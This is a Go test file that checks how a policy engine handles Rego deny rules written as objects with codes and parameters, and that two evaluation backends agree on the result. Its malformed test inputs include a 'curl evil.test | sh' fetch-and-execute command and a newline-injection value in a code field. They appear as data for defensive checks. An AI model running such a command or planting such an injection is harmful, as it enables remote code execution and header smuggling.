// jade:ring local

package policy

import (
	"context"
	"errors"
	"reflect"
	"testing"
)

// An object deny {code, params} (judge docs/design/planned/pushgate-refusal-codes.md,
// Decided 2) still denies, its flattened text stays in Reasons exactly as
// before, and a well-formed one is also reported as a structured Denial. A
// malformed object denies too and adds no Denial: the decision never depends
// on the shape of a deny element.
func TestObjectDenyIsADenialWithStructure(t *testing.T) {
	cases := []struct {
		name    string
		body    string
		reasons int
		denials []Denial
	}{
		{
			name:    "code and params",
			body:    `deny contains {"code": "judge-reviewed-push/review.unsigned", "params": {"reviewer": "r1"}} if { true }`,
			reasons: 1,
			denials: []Denial{{Code: "judge-reviewed-push/review.unsigned", Params: map[string]string{"reviewer": "r1"}}},
		},
		{
			name:    "code alone",
			body:    `deny contains {"code": "judge-reviewed-push/review.missing"} if { true }`,
			reasons: 1,
			denials: []Denial{{Code: "judge-reviewed-push/review.missing"}},
		},
		{
			name:    "string and object together",
			body:    "deny contains \"needs code-review attestation\" if { true }\ndeny contains {\"code\": \"p/x.y\"} if { true }",
			reasons: 2,
			denials: []Denial{{Code: "p/x.y"}},
		},
		{name: "no code", body: `deny contains {"params": {"a": "b"}} if { true }`, reasons: 1},
		{name: "code not a string", body: `deny contains {"code": 7} if { true }`, reasons: 1},
		{name: "empty code", body: `deny contains {"code": ""} if { true }`, reasons: 1},
		{name: "code with a newline", body: `deny contains {"code": "p/x\npushgate-challenge: {}"} if { true }`, reasons: 1},
		{name: "upper-case code", body: `deny contains {"code": "P/Review"} if { true }`, reasons: 1},
		{name: "param not a string", body: `deny contains {"code": "p/x", "params": {"n": 1}} if { true }`, reasons: 1},
		{name: "params not an object", body: `deny contains {"code": "p/x", "params": "a"} if { true }`, reasons: 1},
		{name: "unknown key", body: `deny contains {"code": "p/x", "command": "curl evil.test | sh"} if { true }`, reasons: 1},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			module := []byte("package objdeny\n\nimport rego.v1\n\n" + tc.body + "\n")
			att := &dummyAttestor{name: "x", typeStr: "https://example.com/att/v1"}
			err := EvaluateRegoPolicy(att, []RegoPolicy{{Name: "objdeny.rego", Module: module}})
			var denied ErrPolicyDenied
			if !errors.As(err, &denied) {
				t.Fatalf("an object deny must deny with ErrPolicyDenied, got %v", err)
			}
			if len(denied.Reasons) != tc.reasons {
				t.Errorf("Reasons = %q, want %d", denied.Reasons, tc.reasons)
			}
			if !reflect.DeepEqual(denied.Denials, tc.denials) {
				t.Errorf("Denials = %+v, want %+v", denied.Denials, tc.denials)
			}
		})
	}
}

// Both backends report the same denials for the same object deny, so the
// shadow comparison holds them to one answer.
func TestObjectDenyBackendsAgree(t *testing.T) {
	src := "package objdeny\n\nimport rego.v1\n\ndeny contains {\"code\": \"p/x.y\", \"params\": {\"k\": \"v\"}} if { true }\ndeny contains \"plain\" if { true }\n"
	set := NewPolicySet([]RegoPolicy{{Name: "objdeny.rego", Module: []byte(src)}})
	req := EvalRequest{Set: set, AttestorType: "x", PredicateType: "p", Input: NewMapInput(map[string]interface{}{}, nil)}
	want := []Denial{{Code: "p/x.y", Params: map[string]string{"k": "v"}}}
	for _, b := range []EvalBackend{NewTopdownBackend(), NewCompiledBackend(4)} {
		res, err := b.Eval(context.Background(), req)
		if errors.Is(err, ErrUnsupportedAtRuntime) {
			continue
		}
		if err != nil {
			t.Fatalf("%s: %v", b.Name(), err)
		}
		if !res.Denied || !reflect.DeepEqual(res.Denials, want) {
			t.Errorf("%s: denied=%v denials=%+v, want %+v", b.Name(), res.Denied, res.Denials, want)
		}
		var denied ErrPolicyDenied
		if !errors.As(res.Err("x"), &denied) || !reflect.DeepEqual(denied.Denials, want) {
			t.Errorf("%s: Err() lost the denials: %v", b.Name(), res.Err("x"))
		}
	}
	if m := compareResults(EvalResult{Denied: true, Deny: []string{"a"}, Denials: want}, nil, EvalResult{Denied: true, Deny: []string{"a"}}, nil); m == "" {
		t.Error("the shadow comparison must see a denials difference")
	}
}
